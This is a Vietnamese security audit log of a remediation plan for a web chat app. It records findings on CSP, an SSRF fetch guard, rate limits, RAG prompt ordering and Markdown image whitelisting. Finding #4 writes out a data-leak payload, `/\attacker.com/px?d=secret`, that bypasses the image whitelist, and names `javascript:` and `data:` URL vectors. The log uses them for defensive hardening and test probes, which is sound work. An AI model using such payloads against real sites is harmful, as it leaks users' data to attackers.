duyệt chặn worklet do`'strict-dynamic'`, fallback hợp lệ là `script-src 'self' 'nonce-${nonce}'`không`'strict-dynamic'`vì Vikini không tải script bên thứ 3 và toàn bộ chunk nằm ở`'self'`, tuyệt đối không khôi phục `'unsafe-inline'`). |
|  2  | `DEFECT`         | `[MAJOR]` | `src/lib/core/ssrfGuard.server.ts:239-277`                                      | `[SRC]` `ssrfGuard.server.ts:239-277`, `src/lib/features/chat/googleDocsResolver.server.ts:250-285`                                                                                                                                                                                                    | **D1-F07 — `fetchPinnedHttpsGet` thiếu xử lý nén `Accept-Encoding`/`Content-Encoding` và ngắt sớm socket cho non-2xx**: `googleDocsResolver.server.ts:250-285` trước đây dùng `fetch()` (tự giải nén `gzip`/`br` và bỏ qua body ở `3xx`/`4xx`/`5xx`). Chuyển sang `https.request()` (`ssrfGuard.server.ts:239-277`) mà không gửi `"Accept-Encoding": "identity"` và kiểm tra `Content-Encoding` sẽ làm parser TXT/CSV/PDF/XLSX đọc nhầm byte nén thô; đồng thời nếu không `res.destroy()` ngay khi `status < 200                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              |                                                                                                                    | status >= 300`, trang lỗi/redirect lớn có thể bị gán nhầm `too_large`thay vì giữ đúng nhánh`private`/`not_found`/`bad_request`/redirect. **Yêu cầu sửa**: Chốt hợp đồng trong Mục 6.5 cho `fetchPinnedHttpsGet`: bắt buộc `resolved.url.protocol === "https:"`, đặt tường minh `rejectUnauthorized: true`, `servername`, `headers: { Host: parsedUrl.host, "Accept-Encoding": "identity" }`; gọi `res.destroy()`ngay trên non-2xx (trả`bytes: Buffer.alloc(0)`); từ chối fail-closed nếu nhận `Content-Encoding`khác`identity`(hoặc giải nén có trần`maxBytes`); và dọn listener `AbortSignal`+`res.destroy()` ngay khi abort/quá trần. |
|  3  | `DEFECT`         | `[MAJOR]` | `src/lib/core/rateLimit.ts:46-66`                                               | `[SRC]` `src/lib/core/rateLimit.ts:46-66`, `src/lib/core/rateLimit.ts:137-146`                                                                                                                                                                                                                         | **D1-F03 — Dùng chung khóa rate limit cho các ngưỡng khác nhau gây khóa oan chéo phương thức**: `SLIDING_WINDOW_LUA` (`rateLimit.ts:46-66`) và `consumeInMemory` (`rateLimit.ts:137-146`) đếm chung một ZSET/bộ đếm theo `rl:<key>`. Trong Mục 6.3, `POST`/`DELETE /api/conversations` (`30/60s`) dùng chung `conversations-write:${userId}` với `PATCH /api/conversations` (`60/60s`); `GET` (`120/60s`) dùng chung `conversations-read:${userId}` với `PUT` (`60/60s`); `DELETE /api/messages/[id]` (`30/60s`) dùng chung `messages-write:${userId}` với `PATCH favorite`/`tag` (`60/60s`). Chỉ cần người dùng gửi 31 `PATCH` hợp lệ là lệnh `POST` tạo hội thoại mới lập tức dính `429`. **Yêu cầu sửa**: Tách khóa riêng theo từng mức giới hạn trong Mục 6.3 (ví dụ `conversations-get`, `conversations-put`, `conversations-mutate`, `conversations-patch`, `messages-delete`, `messages-meta`) hoặc thống nhất cùng một ngưỡng cho các endpoint dùng chung khóa.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       |
|  4  | `DEFECT`         | `[MAJOR]` | `src/lib/utils/xssProtection.ts:26-52`                                          | `[ADV]` WHATWG URL special-scheme backslash normalization, `[SRC]` `src/lib/utils/xssProtection.ts:26-52`, `src/app/features/chat/components/BubbleMarkdown.tsx:151-161`                                                                                                                               | **D2-F03 — Lỗ hổng bypass whitelist ảnh Markdown qua `/\attacker.com` và thiếu quy chuẩn origin động / fallback không click**: (a) Theo chuẩn WHATWG URL, đường dẫn tương đối một dấu gạch chéo bắt đầu bằng `/\` (ví dụ `![leak](/\attacker.com/px?d=secret)`) vượt qua kiểm tra `startsWith("/") && !startsWith("//")` nhưng trình duyệt tự chuẩn hóa thành `https://attacker.com/px?d=secret`, tái mở lỗ hổng rò rỉ dữ liệu qua ảnh Markdown. (b) Mục 6.6 chưa yêu cầu tự động nạp origin `https:` của `process.env.NEXT_PUBLIC_SUPABASE_URL` vào `DEFAULT_ALLOWED_MARKDOWN_IMAGE_ORIGINS` (nguy cơ gãy ảnh ở môi trường staging/dự án Supabase khác). (c) Mục 6.6 chưa chốt `SafeMarkdownImage` chỉ render link bấm mở `markdownOpenExternalImage` khi `isValidUrl(src)` hợp lệ, còn URL độc hại (`javascript:`, `data:image/svg+xml`, `/\evil.com`) chỉ render nhãn tĩnh `markdownExternalImageBlocked` (không gắn `<a href="#">`). **Yêu cầu sửa**: Cập nhật Mục 6.6 & `NP-09` bắt buộc kiểm tra đối với đường dẫn tương đối: từ chối `\\` và ký tự điều khiển đồng thời xác minh `new URL(trimmed, "https://vikini.invalid").origin === "https://vikini.invalid"`; nạp động origin `NEXT_PUBLIC_SUPABASE_URL`; chốt hành vi không-clickable cho URL không hợp lệ; bổ sung ca test `/\attacker.com/px` vào `NP-09` và `xssProtection.test.ts`.                                                                                                                                          |
|  5  | `DEFECT`         | `[MAJOR]` | `src/app/api/chat-stream/chatStreamCore.ts:346-386`                             | `[SRC]` `src/app/api/chat-stream/chatStreamCore.ts:346-386`, `src/app/api/chat-stream/chatStreamCore.ts:794-805`                                                                                                                                                                                       | **D2-F01 & D2-F10 — Mơ hồ thứ tự chèn `applyRAGContext` trong `chatStreamCore.ts` gây lệch `gemMeta`, vỡ ngân sách token Strata 12K và dead-code `D2-F10`**: (a) Hiện `buildSystemPrompt` (`chatStreamCore.ts:797`) chỉ xử lý khi `ragContext.sources.length > 0`; nếu không trả toàn bộ `ragContext` khi `ragEnabled && sources.length === 0`, nhánh `RAG_EMPTY_HIT_NOTICE` (`D2-F10`) sẽ không bao giờ kích hoạt. (b) Bước 11 chỉ ghi "trước `resolveGoogleWorkspaceLinks`, bảo toàn `baseSysPromptForGemMeta`" mà không chốt vị trí tuyệt đối quanh dòng `346` và dòng `370-384`: chạy trước dòng `346` sẽ làm `gemMeta.hasSystemInstruction` bị `true` giả cho hội thoại dự án không có GEM; chạy sau dòng `384` sẽ khiến `computeStrataDocsTokenBudget` (cửa sổ 12K Local LLM) và `remainingTokensForDocs` (cloud) bỏ sót token của khối chunk RAG. **Yêu cầu sửa**: Chốt thứ tự chính xác trong Mục 6.6 & Bước 11: (1) `buildSystemPrompt` trả `{ sysPrompt, gemLoadError, ragSources, ragContext }` cho mọi trạng thái `ragEnabled`; (2) tính `baseSysPromptForGemMeta = attachmentResult.sysPrompt` và `sysPromptWithCharts` trước; (3) chạy `applyRAGContext(sysPromptWithCharts, attachmentResult.contents, ragContext)` **trước** `computeStrataDocsTokenBudget` và trừ `estimateTokens(ragContext.contextChunks)` khỏi `remainingTokensForDocs` (cloud); (4) chạy `resolveGoogleWorkspaceLinks`; (5) bảo đảm `formatKnowledgeChunks()` escape cả `<<<KNOWLEDGE*BASE_DATA*(?:START | END)>>>`, marker cũ `[KNOWLEDGE BASE CONTEXT]`/`[END KNOWLEDGE BASE CONTEXT]`và thẻ XML trong`filename`/`content`. |
|  6  | `DEFECT`         | `[MAJOR]` | `src/lib/utils/envValidation.test.ts:1-120`                                     | `[SRC]` `src/lib/utils/envValidation.ts:36-78`, `src/lib/utils/envValidation.test.ts:1-120`, `src/app/api/chat-stream/chatStreamHelpers.test.ts:1-25`, `.agents/scripts/code-freeze-guard.js:227-237`                                                                                                  | **Quản trị Phạm vi & Co-Located Tests — Thiếu 2 tệp test co-located hiện hữu trong Mục 5**: Mục 5 khai báo `[MODIFY]` cho `src/lib/utils/envValidation.ts` (`AUTH_TRUST_HOST`) và `src/app/api/chat-stream/chatStreamHelpers.ts` (`getMaxChatStreamPayloadSize()`), nhưng bỏ sót 2 tệp test tương ứng đã tồn tại là `src/lib/utils/envValidation.test.ts` và `src/app/api/chat-stream/chatStreamHelpers.test.ts`. Theo `code-freeze-guard.js:227-237` (Plan Scope Guard V3.1), sửa tệp test chưa khai báo sẽ bị chặn `force_ask`, còn bỏ qua sẽ thiếu kiểm thử biên cho logic mới. **Yêu cầu sửa**: Bổ sung `[MODIFY] src/lib/utils/envValidation.test.ts` và `[MODIFY] src/app/api/chat-stream/chatStreamHelpers.test.ts` vào Mục 5 và Bước 6, Bước 9 (đồng thời xác nhận `AUTH_TRUST_HOST` là chuỗi tùy chọn không làm sập cold-start nếu cấu hình lạ).                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     |
|  7  | `DEFECT`         | `[MINOR]` | `src/app/api/chat-stream/chatStreamCore.ts:106-112`                             | `[ADV]` Multibyte UTF-8 split across stream chunks, `[SRC]` `src/app/api/chat-stream/chatStreamCore.ts:106-112`, `src/app/api/projects/route.ts:63`                                                                                                                                                    | **D1-F04 — Khuyến nghị chốt cách ghép UTF-8 đa byte trong `readBoundedJsonBody`**: Mục 6.4 nên nêu rõ gom `Uint8Array[]` rồi giải mã 1 lần bằng `Buffer.concat(chunks).toString("utf8")` (tránh gãy ký tự tiếng Việt/emoji khi nằm vắt ngang ranh giới chunk) và bỏ qua `Content-Length` âm/`NaN` trong khi vẫn luôn áp trần theo tổng byte thực đọc từ stream; thêm ca test UTF-8 vắt chunk vào `requestBody.test.ts`.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       |
|  8  | `RISK_DISMISSED` |   `N/A`   | `src/lib/features/byok/byokVault.server.ts:80`                                  | `[SRC]` `byokVault.server.ts:80`, `src/lib/features/novelcrafter/codexEncryption.server.ts:53`, `src/lib/features/novelcrafter/promptStudioPersistence.server.ts:54`, `src/lib/features/novelcrafter/trashPersistence.server.ts:38`, `src/lib/features/novelcrafter/storyEncryption.server.ts:130-131` | **D1-F05 tương thích dữ liệu cũ đã được xác minh an toàn**: Cả 4 module mới đều đã khóa định dạng 3 phần AES-256-GCM trước khi giải mã (không tồn tại dữ liệu CBC/plaintext cũ), `storyEncryption.server.ts` ủy quyền qua `codexEncryption.server.ts`, và `decryptText()` cho `messages`/`conversations`/`gallery`/`legacyStoryStorage` được giữ nguyên.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      |
|  9  | `RISK_DISMISSED` |   `N/A`   | `supabase/migrations/20261012000000_rls_security_audit_cycle_2.sql:17-23`       | `[SRC]` `20261012000000_rls_security_audit_cycle_2.sql:17-23`, `scripts/verify-security-guards.mjs:524-621`                                                                                                                                                                                            | **D2-F06 chữ ký `DROP FUNCTION` và `SG-07` khớp chính xác**: Chữ ký overload đang chạy là `(UUID, VECTOR, DOUBLE PRECISION, INTEGER)` (arity 4) và `(UUID)` (arity 1); `DROP FUNCTION IF EXISTS` + `CREATE OR REPLACE FUNCTION ... SECURITY DEFINER SET search_path = ...` sẽ xóa sạch `/4`, `/1` và đăng ký `/5`, `/2` đạt chuẩn `SG-07`.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    |
| 10  | `RISK_DISMISSED` |   `N/A`   | `src/app/features/chat/components/ChatApp.tsx:287-289`                          | `[SRC]` `ChatApp.tsx:287-289`, `src/app/features/chat/hooks/useConversation.ts:105-107`, `src/app/api/user/allowed-models/route.ts:12`, `src/app/api/batch-gen-quota/route.ts:21`, `tests/e2e/helpers/mock-session.ts:3-8`                                                                             | **D1-F01 không phá luồng `not_whitelisted` hay E2E**: `ChatApp` trả `AccessPendingScreen` trước khi đọc `isLoadingConversations`; `useConversation` không bắn `toast.error` khi SWR lỗi; `allowed-models` và `batch-gen-quota` vẫn mở cho user chờ duyệt; E2E mock session dùng `rank: "pro"`.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                |
| 11  | `RISK_DISMISSED` |   `N/A`   | `src/app/api/chat-stream/streaming/anthropic-stream.ts:505-550`                 | `[SRC]` `gemini-stream.ts:521-534`, `anthropic-stream.ts:505-550`, `openuncensored-stream.ts:488-520`, `venice-stream.ts:427-460`                                                                                                                                                                      | **D2-F08 giữ chặt cặp giao thức tool trên cả 4 provider**: Trả kết quả lỗi có cấu trúc `TOOL_CALL_LIMIT_EXCEEDED` cho các lệnh từ thứ 9 trở đi (đồng bộ cả `toolResultBlocks` và `textOnlyToolResultBlocks` ở Anthropic) giữ tỷ lệ 1:1 giữa `tool_use`/`tool_result` và `functionCall`/`functionResponse`, tránh HTTP 400 ở vòng kế tiếp.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     |

#### Mental Simulation & Adversarial Summary

- **S1 — Build & Packaging**: Nguy cơ tiềm ẩn tại `D1-F02` (thiếu `config.matcher` trên `src/proxy.ts` và thiếu `worker-src 'self'` / kiểm thử `audioWorklet.addModule` dưới `'strict-dynamic'`); `RootLayout` chuyển sang `async` + `await headers()` tương thích Next.js `16.5.3` và giữ nguyên `SG-01` (`src/app/layout.tsx:52`).
- **S2 — Runtime Lifecycle & Resource Cleanup**: `fetchPinnedHttpsGet` (`D1-F07`) cần đóng socket sớm (`res.destroy()`) cho non-2xx, đính `Accept-Encoding: identity` và dọn listener `AbortSignal` để tránh rò socket/lệch mã lỗi; `applyRAGContext` (`D2-F01`/`D2-F10`) cần đứng chính xác sau `baseSysPromptForGemMeta` và trước `computeStrataDocsTokenBudget` để không tràn cửa sổ 12K Local LLM.
- **S3 — Database & Migration**: Migration `20261230133000_rag_rpc_user_ownership.sql` khớp hoàn toàn chữ ký cũ (`match_project_knowledge/4`, `get_project_storage_bytes/1`), thỏa `SG-07`, idempotent và an toàn với `REVOKE/GRANT service_role`.
- **S4 — Concurrency, Quota & State**: Bảng rate limit Mục 6.3 (`D1-F03`) hiện dùng chung khóa giữa các mức giới hạn khác nhau (`30/60s` vs `60/60s`, `60/60s` vs `120/60s`), gây khóa oan chéo phương thức; cần tách khóa rõ ràng.
- **S5 — Security & Adversarial Bypass**: Hai khe hở cần vá trước khi duyệt: (1) bypass zero-CSP trên HTML nếu `src/proxy.ts` loại trừ header `purpose: prefetch` / `next-router-prefetch` sau khi gỡ CSP ở `next.config.ts` (`D1-F02`); (2) bypass whitelist ảnh Markdown qua chuỗi `/\attacker.com/px` theo cơ chế chuẩn hóa backslash của WHATWG URL (`D2-F03`).
- **S6 — Scope & Governance Cap**: Thiếu 2 tệp test co-located (`src/lib/utils/envValidation.test.ts`, `src/app/api/chat-stream/chatStreamHelpers.test.ts`) trong Mục 5 File Manifest (`Plan Scope Guard` V3.1); không chạm `.agents/**` hay `AGENTS.md`, `docs/CHANGELOG.md` còn dư ~13 KB dưới trần `35,000` bytes.

[CHANGES_REQUESTED]

### Audit Run 2

- **Reviewer**: `@reviewer` — `[REVIEWER_MODEL: Gemini 4 Neon (High)]`
- **Chế độ**: Primary Architecture Review — Re-Audit Revision 2 (Tier 2 High-Risk Gatekeeper)
- **Kết quả `verify-plan.mjs`**: `[CMD]` `node scripts/verify-plan.mjs docs/plans/active/2026-12-30-audit-remediation-d1-d2-plan.md` -> `VERIFY_PLAN: PASS (0 failures, 0 warnings)`, `CRITIC_REQUIRED yes` (31 tệp nhạy cảm).
- **Kiểm tra manifest đĩa**: `[CMD]` PowerShell `Test-Path -LiteralPath` xác minh `0` sai lệch `[NEW]`/`[MODIFY]` trên toàn bộ tệp khai báo ở Mục 5 (kể cả 2 tệp test mới bổ sung).
- **Kiểm tra phát hiện vòng trước (Audit Run 1)**:
  1. `[MAJOR]` #1 (`D1-F02` — `src/proxy.ts` matcher, prefetch zero-CSP bypass & `AudioWorklet`): **ĐÃ SỬA** — Mục 6.2 chốt tường minh `export const config = { matcher: ["/((?!api(?:/|$)|_next/static|_next/image|favicon\\.ico).*)"] }` không dùng `missing` prefetch, thêm `worker-src 'self'`, thêm origin `supabaseUrl` hợp lệ vào cả `img-src` & `connect-src`, và mở rộng `WP-02` kiểm chứng `audioWorklet.addModule('/worklets/pcm16-processor.js')` + fallback an toàn.
  2. `[MAJOR]` #2 (`D1-F07` — `fetchPinnedHttpsGet` compression & non-2xx early abort): **ĐÃ SỬA** — Mục 6.5 & Invariant #6 chốt đầy đủ 6 bước: chỉ nhận `https:`, `rejectUnauthorized: true`, `servername`, `"Accept-Encoding": "identity"`, `res.destroy()` ngay trên non-2xx (`bytes: Buffer.alloc(0)`), fail-closed khi `Content-Encoding` khác `identity`, và dọn listener `AbortSignal` ở mọi nhánh kết thúc.
  3. `[MAJOR]` #3 (`D1-F03` — Khóa rate limit dùng chung gây khóa oan chéo phương thức): **ĐÃ SỬA** — Mục 6.3 tách khóa riêng theo từng mức giới hạn (`conversations-get`, `conversations-mutate`, `conversations-patch`, `conversations-put`, `messages-delete`, `messages-meta`), loại bỏ hoàn toàn xung đột bộ đếm.
  4. `[MAJOR]` #4 (`D2-F03` — WHATWG URL `/\attacker.com` bypass, dynamic Supabase origin & fallback không click): **ĐÃ SỬA** — Mục 6.6 & `NP-09` bổ sung `getAllowedMarkdownImageOrigins()` nạp động `NEXT_PUBLIC_SUPABASE_URL`, chặn `\\`/ký tự điều khiển kèm kiểm tra `new URL(trimmed, "https://vikini.invalid").origin === "https://vikini.invalid"`, chốt nhãn tĩnh `markdownExternalImageBlocked` không click cho URL độc hại, và thêm probe `/\attacker.com/px`.
  5. `[MAJOR]` #5 (`D2-F01` & `D2-F10` — Thứ tự pipeline `applyRAGContext` trong `chatStreamCore.ts`): **ĐÃ SỬA** — Mục 6.6 & Bước 11 khóa chặt 5 bước: `buildSystemPrompt` luôn trả `ragContext` kể cả khi `ragEnabled && sources.length === 0`, giữ `baseSysPromptForGemMeta` trước `applyRAGContext`, chạy `applyRAGContext` trước `computeStrataDocsTokenBudget` và trừ `estimateTokens(ragContext.contextChunks)` khỏi ngân sách cloud trước `resolveGoogleWorkspaceLinks`, đồng thời escape đủ cả marker mới/cũ và XML.
  6. `[MAJOR]` #6 (Quản trị Phạm vi & Co-Located Tests): **ĐÃ SỬA** — Đã bổ sung `[MODIFY] src/lib/utils/envValidation.test.ts` và `[MODIFY] src/app/api/chat-stream/chatStreamHelpers.test.ts` vào Mục 5 và Bước 6, Bước 9.
  7. `[MINOR]` #7 (`D1-F04` — Ghép UTF-8 đa byte & `Content-Length` âm/`NaN`): **ĐÃ SỬA** — Mục 6.4, Bước 1 & Invariant #4 chốt gom `Uint8Array[]` + giải mã 1 lần qua `Buffer.concat(chunks, totalBytes).toString("utf8")`, bỏ qua `Content-Length <= 0`/`NaN`, kèm ca test tiếng Việt/emoji vắt ngang chunk.
- **Tổng hợp kết quả**: `0` `[BLOCKER]` | `0` `[MAJOR]` | `0` `[MINOR]` | `5` `RISK_DISMISSED` ➔ **Đạt điều kiện chuyển sang Independent Critic Pass (`Awaiting Critic`)**.

#### Critic Findings

|  #  | Loại             |  Mức  | file:line                                                   | Bằng chứng                                                                                                                                                                                                              | Lý do                                                                                                                                                                                                                                                                                                                                                                                                                   |
| :-: | :--------------- | :---: | :---------------------------------------------------------- | :---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------ | --- | ------------- | ------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
|  1  | `RISK_DISMISSED` | `N/A` | `node_modules/next/dist/compiled/path-to-regexp/index.js:1` | `[SRC]` `node_modules/next/dist/compiled/path-to-regexp/index.js:1`, `node_modules/next/dist/docs/app/api-reference/file-conventions/proxy.md:72-80`, `src/lib/features/voice/audioPcmCapture.ts:147`                   | **Xác minh biểu thức matcher `src/proxy.ts` biên dịch sạch trên `path-to-regexp` của Next.js 16.5.3**: Lexer trong `path-to-regexp/index.js:1` cho phép nhóm không bắt `(?!...)` và `(?:/                                                                                                                                                                                                                               | $)`lồng nhau bên trong pattern`((?!api(?:/ | $)  | \_next/static | \_next/image | favicon\.ico)._)`mà không ném lỗi`Capturing groups are not allowed`; loại trừ chính xác `/api`, `/api/_`, `\_next/static`, `\_next/image`, `favicon.ico`đồng thời giữ phủ CSP 100% lên mọi trang HTML (kể cả request kèm header prefetch) và bảo vệ`AudioWorklet`qua`worker-src 'self'`+ probe`WP-02`. |
|  2  | `RISK_DISMISSED` | `N/A` | `src/lib/core/ssrfGuard.server.ts:239-277`                  | `[SRC]` `ssrfGuard.server.ts:239-277`, `src/lib/features/chat/googleDocsResolver.server.ts:250-285`                                                                                                                     | **Hợp đồng `fetchPinnedHttpsGet` loại bỏ rủi ro hỏng nén và lỗi phân loại non-2xx**: Yêu cầu `https:`, `rejectUnauthorized: true`, `servername`, `"Accept-Encoding": "identity"`, ngắt sớm `res.destroy()` trên non-2xx (`bytes: Buffer.alloc(0)`), từ chối fail-closed `Content-Encoding` khác `identity`, và gỡ listener `AbortSignal` bảo toàn nguyên vẹn hành vi `googleDocsResolver.server.ts` mà không rò socket. |
|  3  | `RISK_DISMISSED` | `N/A` | `src/lib/core/rateLimit.ts:46-66`                           | `[SRC]` `src/lib/core/rateLimit.ts:46-66`, `src/lib/core/rateLimit.ts:137-146`                                                                                                                                          | **Phân tách khóa rate limit loại bỏ hoàn toàn khóa oan chéo phương thức**: Mỗi mức giới hạn ở Mục 6.3 nay gắn một khóa độc lập (`conversations-get`, `conversations-mutate`, `conversations-patch`, `conversations-put`, `messages-delete`, `messages-meta`), tương thích 100% với cả Redis Lua sliding window và bộ nhớ fallback.                                                                                      |
|  4  | `RISK_DISMISSED` | `N/A` | `src/lib/utils/xssProtection.ts:26-52`                      | `[SRC]` `src/lib/utils/xssProtection.ts:26-52`, `src/app/features/chat/components/BubbleMarkdown.tsx:151-161`                                                                                                           | **Chặn triệt để vector bypass `/\attacker.com` và URL độc hại trên Markdown image**: Kiểm tra từ chối `\\` + ký tự điều khiển (`0x00..0x1f`, `0x7f`) kết hợp đối chiếu `new URL(trimmed, "https://vikini.invalid").origin === "https://vikini.invalid"`, nạp động origin `NEXT_PUBLIC_SUPABASE_URL`, và khóa fallback không click cho URL không hợp lệ đóng kín lỗ hổng `D2-F03`.                                       |
|  5  | `RISK_DISMISSED` | `N/A` | `src/app/api/chat-stream/chatStreamCore.ts:346-386`         | `[SRC]` `src/app/api/chat-stream/chatStreamCore.ts:346-386`, `src/app/api/chat-stream/chatStreamCore.ts:794-805`, `src/lib/utils/envValidation.test.ts:1-120`, `src/app/api/chat-stream/chatStreamHelpers.test.ts:1-25` | **Chuỗi pipeline RAG 5 bước và phạm vi file manifest đã đồng bộ tuyệt đối**: Thứ tự `buildSystemPrompt` (trả đủ `ragContext`) -> `baseSysPromptForGemMeta` -> `applyRAGContext` -> tính/trừ ngân sách token (Local 12K & Cloud) -> `resolveGoogleWorkspaceLinks` giữ sạch `gemMeta`, kích hoạt đủ `D2-F10`, tránh tràn ngữ cảnh Local LLM; 2 tệp test co-located đã có mặt đầy đủ trong Mục 5.                          |

#### Mental Simulation & Adversarial Summary

- **S1 — Build & Packaging**: `src/proxy.ts` matcher đã kiểm chứng hợp lệ trên `path-to-regexp`, `next.config.ts` tách riêng `/api/:path*` không trùng CSP, `RootLayout` async + `nonce` thỏa `SG-01`, và `WP-02` bao phủ cả `AudioWorklet` trên bản build production.
- **S2 — Runtime Lifecycle & Resource Cleanup**: `fetchPinnedHttpsGet` đóng socket sớm ở non-2xx, chặn nén ngoài `identity` và gỡ `AbortSignal`; `readBoundedJsonBody` ghép UTF-8 một lần bằng `Buffer.concat` và hủy reader sớm khi vượt trần; `applyRAGContext` chạy trước `computeStrataDocsTokenBudget`.
- **S3 — Database & Migration**: Migration `20261230133000_rag_rpc_user_ownership.sql` giữ nguyên trạng sạch, khớp overload cũ (`match_project_knowledge/4`, `get_project_storage_bytes/1`), đạt `SG-07`, có nhánh fallback `DbPushMissingLocalError` và kiểm chứng `pg_proc` read-only.
- **S4 — Concurrency, Quota & State**: Toàn bộ 18 nhóm endpoint/phương thức tại Mục 6.3 dùng khóa rate limit tách bạch theo ngưỡng; `useConversation(isAuthed && !isPendingAccess)` + tắt SWR retry `401/403` tránh bão request ở màn hình chờ duyệt.
- **S5 — Security & Adversarial Bypass**: Đã bịt kín 2 khe hở vòng 1 (zero-CSP prefetch bypass trên `src/proxy.ts` và `/\attacker.com` WHATWG URL bypass trên `isAllowedMarkdownImageUrl`), cùng toàn bộ 17 phát hiện `D1-F01..D1-F07` và `D2-F01..D2-F10`.
- **S6 — Scope & Governance Cap**: Toàn bộ tệp sửa/tạo mới và tệp test co-located (bao gồm `envValidation.test.ts` và `chatStreamHelpers.test.ts`) đã khai báo đầy đủ trong Mục 5 cho `Plan Scope Guard` V3.1; `CRITIC_REQUIRED yes` yêu cầu phiên Independent Critic Pass tươi trước khi phê duyệt.

[AWAITING_CRITIC]

### Audit Run 3 (Independent Critic Pass)

- **Reviewer**: `@reviewer` — `[REVIEWER_MODEL: Gemini 4 Neon (High) (critic)]`
- **Chế độ**: Fresh Zero-History Independent Critic Pass (Tier 2 High-Risk Gatekeeper)
- **Kết quả `verify-plan.mjs` (đầu vào)**: `[CMD]` `node scripts/verify-plan.mjs docs/plans/active/2026-12-30-audit-remediation-d1-d2-plan.md` -> `VERIFY_PLAN: PASS (0 failures, 0 warnings)`, `CRITIC_REQUIRED yes` (31 tệp nhạy cảm).
- **Kết quả `verify-docs.mjs`**: `[CMD]` `node scripts/verify-docs.mjs --strict-shorthand` -> `PASS` (`docs/CHANGELOG.md` `21,952` bytes < `35,000` bytes; 0 broken links; 0 legacy paths).
- **Kiểm tra phát hiện vòng trước (Audit Runs 1–2)**: Xác minh độc lập đối chiếu trực tiếp mã nguồn sống xác nhận toàn bộ 6 `[MAJOR]` và 1 `[MINOR]` từ Audit Run 1 đều **ĐÃ SỬA** hoàn chỉnh ở Revision 2; không phát sinh `[BLOCKER]` hay `[MAJOR]` mới trên cả 5 vùng trọng yếu (CSP/Next.js 16.5.3, Auth/Pending UX, SSRF/Rate-Limit/Body-Cap/GCM, AI/RAG/Markdown/SQL RPC, và Plan Scope Guard V3.1).
- **Tổng hợp kết quả**: `0` `[BLOCKER]` | `0` `[MAJOR]` | `1` `[MINOR]` (advisory) | `6` `RISK_DISMISSED` ➔ **Đủ điều kiện phê duyệt (`Approved`)**.

CRITIC_VERDICT: AGREE

#### Critic Findings

|  #  | Loại             |    Mức    | file:line                                                               | Bằng chứng                                                                                                                                                                                                                                                                                                   | Lý do                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                |
| :-: | :--------------- | :-------: | :---------------------------------------------------------------------- | :----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------ |
|  1  | `RISK_DISMISSED` |   `N/A`   | `scripts/verify-security-guards.mjs:389-394`                            | `[SRC]` `scripts/verify-security-guards.mjs:389-394`, `src/app/layout.tsx:41-52`, `next.config.ts:44-101`, `node_modules/next-themes/dist/index.mjs:1`, `[CMD]` `git grep` xác nhận 0 `force-static`/`generateStaticParams`/`use cache` trong `src/`                                                         | **D1-F02 — Tương thích tuyệt đối với `SG-01..SG-11`, `next-themes` và Dynamic SSR của Next.js 16.5.3**: `SG-01` cắt chuỗi từ vị trí `dangerouslySetInnerHTML`, nên `<script nonce={nonce} dangerouslySetInnerHTML={{ __html: LANGUAGE_BOOTSTRAP_SCRIPT }} />` vẫn khớp whitelist tại `src/app/layout.tsx:52`; `ThemeProvider` (`next-themes`) gắn `nonce: typeof window == "undefined" ? d : ""` kèm `suppressHydrationWarning: true` tránh hydration mismatch; không có trang nào khóa `force-static`; tách CSP khỏi `/:path*` sang `src/proxy.ts` (`matcher` loại trừ `api(?:/                                                                                                                     | $)`) và `/api/:path\*`trong`next.config.ts` đảm bảo đúng 1 header CSP cho mọi route. |
|  2  | `RISK_DISMISSED` |   `N/A`   | `src/app/features/layout/components/GlobalCommandPalette.tsx:31-89`     | `[SRC]` `GlobalCommandPalette.tsx:31-89`, `src/app/features/chat/components/ChatApp.tsx:89`, `src/app/features/chat/hooks/useConversation.ts:24-31`, `src/app/api/describe-image/route.ts:36-49`, `[CMD]` `git grep 'features/auth/auth' src/app/api/`                                                       | **D1-F01 — Không còn đường gọi `useConversation()` rò 403 trên màn hình chờ duyệt và toàn bộ resource API routes đã phủ kín**: `GlobalCommandPalette` chỉ mount `OpenPalette` (`useAppFrameState` -> `useConversation`) khi `status === "authenticated" && !isChatAppRoute(pathname) && isOpen`, nên truyền `useConversation(isAuthed && !isPendingAccess)` ở `ChatApp.tsx:89` kết hợp chặn SWR retry `401/403` triệt tiêu bão 403 cho user `not_whitelisted`. Toàn bộ các route `auth()` còn lại ngoài danh sách (`describe-image`, `edit-image`, `edit-image-multi`, `generate-image`, `reference-upload-url`) đều đã tự kiểm tra DB `getUserProfile()` (`is_blocked` & `not_whitelisted`).        |
